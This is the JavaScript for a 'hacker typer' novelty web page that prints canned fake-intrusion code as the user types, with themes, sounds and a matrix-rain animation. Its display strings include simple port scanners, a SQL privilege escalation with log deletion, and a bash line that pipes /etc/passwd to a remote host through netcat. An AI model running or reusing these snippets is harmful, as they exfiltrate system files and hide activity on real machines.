/* ============================================================
   Geek Typer Pro — Full JavaScript
   ============================================================ */

/* ---------- 1. THEMES (rang badalne ke liye) ---------- */
const themes = {
  matrix:    { bg:'#000000', fg:'#00ff41', dim:'#007a1f' },
  cyberpunk: { bg:'#0a0a12', fg:'#00e5ff', dim:'#006680' },
  mrorobot:  { bg:'#0b0f0b', fg:'#3aff6b', dim:'#1a7a33' },
  nsa:       { bg:'#000000', fg:'#ffffff', dim:'#888888' },
  redalert:  { bg:'#150000', fg:'#ff3b3b', dim:'#7a1a1a' },
  amber:     { bg:'#0d0700', fg:'#ffb000', dim:'#7a5500' },
  violet:    { bg:'#0a0010', fg:'#c77dff', dim:'#5a2a7a' },
};

let currentFg = themes.matrix.fg;

/* ---------- 2. CODE SNIPPETS (fake code) ---------- */
const code = {
  python: [
    'import socket, threading, sys',
    'from cryptography.fernet import Fernet',
    '',
    'class Exploit:',
    '    def __init__(self, target):',
    '        self.target = target',
    '        self.key = Fernet.generate_key()',
    '',
    '    def scan_ports(self, range_=(1, 1024)):',
    '        for port in range(*range_):',
    '            if self._probe(port):',
    '                print(f"[+] {port} open")',
    '',
    '    def _probe(self, port):',
    '        s = socket.socket()',
    '        s.settimeout(0.1)',
    '        try:',
    '            s.connect((self.target, port))',
    '            return True',
    '        except:',
    '            return False',
    '        finally:',
    '            s.close()',
    '',
    '# begin intrusion sequence',
    'exp = Exploit("192.168.1.104")',
    'exp.scan_ports()',
    'print("[*] intrusion complete")',
  ],
  js: [
    'const net = require("net");',
    'const crypto = require("crypto");',
    '',
    'class Intrusion {',
    '  constructor(host, port) {',
    '    this.host = host;',
    '    this.port = port;',
    '    this.key = crypto.randomBytes(32);',
    '  }',
    '  async probe() {',
    '    return new Promise(resolve => {',
    '      const sock = new net.Socket();',
    '      sock.setTimeout(500);',
    '      sock.on("connect", () => { sock.destroy(); resolve(true); });',
    '      sock.on("error", () => resolve(false));',
    '      sock.connect(this.port, this.host);',
    '    });',
    '  }',
    '}',
    '',
    'const x = new Intrusion("192.168.1.104", 22);',
    'x.probe();',
  ],
  cpp: [
    '#include <iostream>',
    '#include <sys/socket.h>',
    '#include <arpa/inet.h>',
    '',
    'int probe(const char* host, int port) {',
    '    int sock = socket(AF_INET, SOCK_STREAM, 0);',
    '    sockaddr_in addr{};',
    '    addr.sin_family = AF_INET;',
    '    addr.sin_port = htons(port);',
    '    inet_pton(AF_INET, host, &addr.sin_addr);',
    '    if (connect(sock, (sockaddr*)&addr, sizeof(addr)) == 0) {',
    '        close(sock);',
    '        return 1;',
    '    }',
    '    close(sock);',
    '    return 0;',
    '}',
    '',
    'int main() {',
    '    for (int p = 1; p < 1024; ++p) {',
    '        if (probe("192.168.1.104", p)) {',
    '            std::cout << "[+] port " << p << std::endl;',
    '        }',
    '    }',
    '    return 0;',
    '}',
  ],
  bash: [
    '#!/bin/bash',
    'TARGET="192.168.1.104"',
    '',
    'echo "[*] scanning $TARGET"',
    'for port in $(seq 1 1024); do',
    '  (echo > /dev/tcp/$TARGET/$port) >/dev/null 2>&1 && \\',
    '    echo "[+] $port open"',
    'done',
    '',
    'tail -f /var/log/auth.log | grep -i "session opened"',
    'tar czf - /etc/passwd | nc $TARGET 4444',
    'echo "[*] exfil complete"',
  ],
  sql: [
    "SELECT u.id, u.username, u.password_hash",
    "FROM users u",
    "WHERE u.role = 'admin'",
    "ORDER BY u.id DESC;",
    "",
    "UPDATE users SET role = 'admin' WHERE id = 1;",
    "INSERT INTO audit_log (event, target, timestamp)",
    "VALUES ('intrusion', '192.168.1.104', NOW());",
    "",
    "DELETE FROM logs WHERE date < DATE_SUB(NOW(), INTERVAL 30 DAY);",
  ],
  html: [
    '<div id="terminal">',
    '  <span class="prompt">&gt;</span>',
    '  <span class="cmd">sudo nmap -sV 192.168.1.104</span>',
    '</div>',
    '',
    '<script>',
    '  const target = "192.168.1.104";',
    '  const ports = [22, 80, 443, 3306];',
    '  ports.forEach(p => console.log(target, p));',
    '</script>',
  ],
};

/* ---------- 3. SYNTAX HIGHLIGHT ---------- */
const KW_REGEX = /(#[^\n]*|\/\/[^\n]*|--[^\n]*)|('[^'\n]*'|"[^"\n]*")|\b(def|return|if|else|elif|for|while|class|import|from|function|const|let|var|int|void|public|static|print|async|await|new|this|SELECT|FROM|WHERE|INSERT|UPDATE|DELETE|ORDER|BY|AND|OR|NOT|NULL|INTO|VALUES|SET|echo|sudo|nmap|include)\b/g;

function highlight(text) {
  const esc = text
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');

  return esc.replace(KW_REGEX, (m, c, s, k) => {
    if (c) return `<span class="comment">${c}</span>`;
    if (s) return `<span class="str">${s}</span>`;
    if (k) return `<span class="kw">${k}</span>`;
    return m;
  });
}

/* ---------- 4. TERMINAL ENGINE ---------- */
const term = document.getElementById('term');
const PROMPT = 'root@shadow:~# ';

let currentLang = 'python';
let stream = [];
let streamIdx = 0;
let buffer = PROMPT;
let speed = 5;

function buildStream() {
  const out = [];
  for (const line of code[currentLang]) {
    for (const ch of line) out.push(ch);
    out.push('\n');
  }
  return out;
}

function render() {
  const lines = buffer.split('\n');
  let b = buffer;
  if (lines.length > 250) b = lines.slice(-250).join('\n');
  term.innerHTML = highlight(b) + '<span class="caret"></span>';
  term.scrollTop = term.scrollHeight;
}

function append(chunk) {
  buffer += chunk;
  render();
}

function emit() {
  if (streamIdx >= stream.length) {
    stream = buildStream();
    streamIdx = 0;
  }
  const n = 2 + Math.floor(Math.random() * 4) + Math.floor(speed / 3);
  let chunk = '';
  for (let i = 0; i < n && streamIdx < stream.length; i++) {
    chunk += stream[streamIdx++];
  }
  append(chunk);
  typeSound();
}

/* ---------- 5. SOUND (Web Audio API) ---------- */
let soundOn = true;
let audioCtx;

function typeSound() {
  if (!soundOn) return;
  try {
    if (!audioCtx) {
      audioCtx = new (window.AudioContext || window.webkitAudioContext)();
    }
    const o = audioCtx.createOscillator();
    const g = audioCtx.createGain();
    o.type = 'square';
    o.frequency.value = 500 + Math.random() * 600;
    g.gain.value = 0.02;
    o.connect(g);
    g.connect(audioCtx.destination);
    o.start();
    g.gain.exponentialRampToValueAtTime(0.0001, audioCtx.currentTime + 0.03);
    o.stop(audioCtx.currentTime + 0.04);
  } catch (err) { /* ignore */ }
}

/* ---------- 6. POPUP ---------- */
const popupEl = document.getElementById('popup');
const popupBox = popupEl.querySelector('.box');
let popupTimer;

function popup(msg, color) {
  popupBox.textContent = msg;
  const c = color || getComputedStyle(document.documentElement)
    .getPropertyValue('--fg').trim();
  popupBox.style.color = c;
  popupBox.style.borderColor = c;
  popupBox.style.boxShadow = `0 0 40px ${c}`;
  popupEl.classList.add('show');
  clearTimeout(popupTimer);
  popupTimer = setTimeout(() => popupEl.classList.remove('show'), 1400);
}

popupEl.addEventListener('click', () => popupEl.classList.remove('show'));

/* ---------- 7. KEYBOARD HANDLING ---------- */
document.addEventListener('keydown', e => {
  const tag = e.target.tagName;
  if (tag === 'INPUT' || tag === 'SELECT' || tag === 'TEXTAREA') return;
  if (e.ctrlKey || e.metaKey || e.altKey) return;

  // ENTER = popup
  if (e.key === 'Enter') {
    e.preventDefault();
    buffer += '\n' + PROMPT;
    render();
    const msgs = [
      'ACCESS GRANTED', 'ACCESS DENIED', 'FIREWALL BYPASSED',
      'ROOT ACQUIRED', 'SYSTEM COMPROMISED', 'TARGET LOCKED',
    ];
    popup(msgs[Math.floor(Math.random() * msgs.length)]);
    return;
  }

  // TAB = scan popup
  if (e.key === 'Tab') {
    e.preventDefault();
    popup('SCANNING TARGET...');
    return;
  }

  // BACKSPACE = delete char
  if (e.key === 'Backspace') {
    e.preventDefault();
    buffer = buffer.slice(0, -1);
    render();
    return;
  }

  // Any other key = emit fake code
  if (e.key.length === 1) {
    e.preventDefault();
    emit();
  }
});

/* ---------- 8. THEME SWITCHER ---------- */
const themeSel = document.getElementById('themeSel');

Object.keys(themes).forEach(name => {
  const o = document.createElement('option');
  o.value = name;
  o.textContent = name;
  themeSel.appendChild(o);
});

function applyTheme(name) {
  const t = themes[name];
  document.documentElement.style.setProperty('--bg', t.bg);
  document.documentElement.style.setProperty('--fg', t.fg);
  document.documentElement.style.setProperty('--dim', t.dim);
  currentFg = t.fg;
}

themeSel.onchange = e => applyTheme(e.target.value);
applyTheme('matrix');

/* ---------- 9. LANGUAGE SWITCHER ---------- */
document.getElementById('langSel').onchange = e => {
  currentLang = e.target.value;
  stream = [];
  streamIdx = 0;
  buffer = PROMPT;
  render();
};

/* ---------- 10. SPEED SLIDER ---------- */
document.getElementById('speed').oninput = e => {
  speed = +e.target.value;
};

/* ---------- 11. AUTO MODE ---------- */
let autoOn = false;
const autoBtn = document.getElementById('autoBtn');

function autoLoop() {
  if (!autoOn) return;
  emit();
  setTimeout(autoLoop, Math.max(20, 130 - speed * 10));
}

autoBtn.onclick = () => {
  autoOn = !autoOn;
  autoBtn.textContent = autoOn ? 'Auto: ON' : 'Auto';
  if (autoOn) autoLoop();
};

/* ---------- 12. SOUND BUTTON ---------- */
const soundBtn = document.getElementById('soundBtn');
soundBtn.onclick = () => {
  soundOn = !soundOn;
  soundBtn.textContent = 'Sound: ' + (soundOn ? 'On' : 'Off');
};

/* ---------- 13. FULLSCREEN ---------- */
document.getElementById('fsBtn').onclick = () => {
  if (!document.fullscreenElement) document.documentElement.requestFullscreen();
  else document.exitFullscreen();
};

/* ---------- 14. MATRIX RAIN (canvas) ---------- */
const canvas = document.getElementById('matrix');
const ctx = canvas.getContext('2d');
let cols = 0;
let drops = [];
const matrixChars = 'ｱｲｳｴｵｶｷｸｹｺｻｼｽｾｿﾀﾁﾂﾃﾄﾅﾆﾇﾈﾉ0123456789ABCDEF';

function resizeMatrix() {
  canvas.width = innerWidth;
  canvas.height = innerHeight;
  cols = Math.floor(canvas.width / 14);
  drops = Array(cols).fill(0).map(() => Math.floor(Math.random() * canvas.height / 14));
}

resizeMatrix();
addEventListener('resize', resizeMatrix);

function drawMatrix() {
  ctx.fillStyle = 'rgba(0,0,0,0.08)';
  ctx.fillRect(0, 0, canvas.width, canvas.height);
  ctx.fillStyle = currentFg;
  ctx.font = '14px monospace';
  for (let i = 0; i < cols; i++) {
    const ch = matrixChars[Math.floor(Math.random() * matrixChars.length)];
    const y = drops[i] * 14;
    ctx.fillText(ch, i * 14, y);
    if (y > canvas.height && Math.random() > 0.975) drops[i] = 0;
    drops[i]++;
  }
}

setInterval(drawMatrix, 60);

/* ---------- 15. STATUS BAR (live update) ---------- */
setInterval(() => {
  document.getElementById('lat').textContent = 5 + Math.floor(Math.random() * 45);
  document.getElementById('pkt').textContent = Math.floor(Math.random() * 99999);
  document.getElementById('mode').textContent =
    ['PASSIVE', 'ACTIVE', 'STEALTH', 'TUNNEL', 'BYPASS'][Math.floor(Math.random() * 5)];
}, 1200);

/* ---------- 16. LOAD BARS ---------- */
setInterval(() => {
  document.getElementById('loadBar').style.transform =
    `scaleX(${0.2 + Math.random() * 0.75})`;
  document.getElementById('encBar').style.transform =
    `scaleX(${0.3 + Math.random() * 0.7})`;
}, 1300);

/* ---------- 17. NETWORK GRID ---------- */
const netGrid = document.getElementById('netGrid');
for (let i = 0; i < 128; i++) {
  netGrid.appendChild(document.createElement('span'));
}

setInterval(() => {
  const cells = netGrid.children;
  for (let i = 0; i < 8; i++) {
    const c = cells[Math.floor(Math.random() * cells.length)];
    c.className = '';
    if (Math.random() < 0.7) c.classList.add('on');
    else if (Math.random() < 0.3) c.classList.add('warn');
  }
}, 180);

/* ---------- 18. TARGET LIST ---------- */
const targets = [
  '192.168.1.1', '192.168.1.104', '10.0.0.7',
  '172.16.0.12', '203.0.113.5', '198.51.100.9',
];
const targetStates = ['scanning', 'open', 'locked', 'bypass', 'found'];

function updateTargets() {
  const el = document.getElementById('targetList');
  el.innerHTML = targets.map(t => {
    const st = targetStates[Math.floor(Math.random() * targetStates.length)];
    const color = st === 'open' ? 'var(--fg)'
                : st === 'locked' ? '#ffcc00'
                : 'var(--dim)';
    return `<div>${t} <span style="color:${color}">[${st}]</span></div>`;
  }).join('');
}

updateTargets();
setInterval(updateTargets, 2200);

/* ---------- 19. INIT (start) ---------- */
render();
